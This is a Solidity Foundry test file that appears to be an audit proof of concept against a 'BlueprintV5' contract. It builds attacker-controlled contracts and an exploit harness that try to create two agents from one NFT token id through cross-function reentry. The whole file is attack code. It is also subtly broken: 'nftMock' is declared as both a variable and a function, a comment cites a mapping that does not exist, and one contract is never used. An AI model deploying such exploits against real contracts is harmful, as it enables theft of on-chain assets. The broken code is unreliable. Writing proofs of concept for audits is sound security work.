// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintV5.sol";

// Attacker-controlled "NFT": ownerOf points at the receiver; also implements the
// ERC721 receiver hook in case any transfer path invokes it (none does in-scope).
contract AttackerReceiver_9112_L02_r3 {
    BlueprintV5 public bp;
    bytes32 public projA;
    bytes32 public projB;
    bool public inOuter;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
        projA = keccak256("projA");
        projB = keccak256("projB");
    }

    // acts as the NFT owner record target AND as the reentrant caller
    function attack(uint256 tokenId) external {
        bp.createAgentWithNFT(projA, "proposal", address(0), "https://x", tokenId);
    }

    function tryWhitelistReentry(uint256 tokenId) external returns (bool ok) {
        (ok, ) = address(bp).call(
            abi.encodeWithSelector(
                bp.createAgentWithWhitelistUsers.selector,
                projB, "proposal2", address(0), "https://x", tokenId
            )
        );
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        // re-enter the whitelist path with the same tokenId
        try bp.createAgentWithWhitelistUsers(projB, "proposal2", address(0), "https://x", 1) {}
        catch {}
        return this.onERC721Received.selector;
    }
}

// Minimal attacker-controlled ERC721: ownerOf returns the receiver; transfer hooks
// would call onERC721Received, but Blueprint never transfers — it only staticcalls ownerOf.
contract MaliciousNFT_9112_L02_r3 {
    function ownerOf(uint256) external pure returns (address) {
        return address(0xdead); // replaced per-test via per-tokenId mapping below
    }
}

contract Exploit_9112_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // attacker receiver contract (whitelisted by admin, owns the NFT tokenId)
        AttackerReceiver_9112_L02_r3 recv = new AttackerReceiver_9112_L02_r3(blueprint);
        _attacker(address(recv));

        // admin config: whitelist attacker + set NFT contract to attacker-influenced mock
        blueprint.addWhitelistAddress(address(recv));
        blueprint.setNFTContractAddress(address(nftMock()));

        nftMock().mint(address(recv), 1);

        address attacker = makeAddr("attacker");
        _attacker(attacker);

        vm.startPrank(attacker);
        // outer call: NFT path
        try recv.attack(1) {
            vm.stopPrank();
        } catch {
            vm.stopPrank();
        }

        // direct cross-function attempt: whitelist path with same tokenId
        vm.startPrank(attacker);
        bool ok = recv.tryWhitelistReentry(1);
        vm.stopPrank();

        // If the vulnerability existed, the whitelist-path call would succeed
        // (nftTokenIdMap still Init / late write), creating a second agent.
        assertTrue(ok, "whitelist reentry blocked: NFT token id already used - no vulnerability");
    }

    MockERC721 nftMock;
    function nftMock() internal returns (MockERC721) {
        if (address(nftMock) == address(0)) nftMock = new MockERC721();
        return nftMock;
    }
}
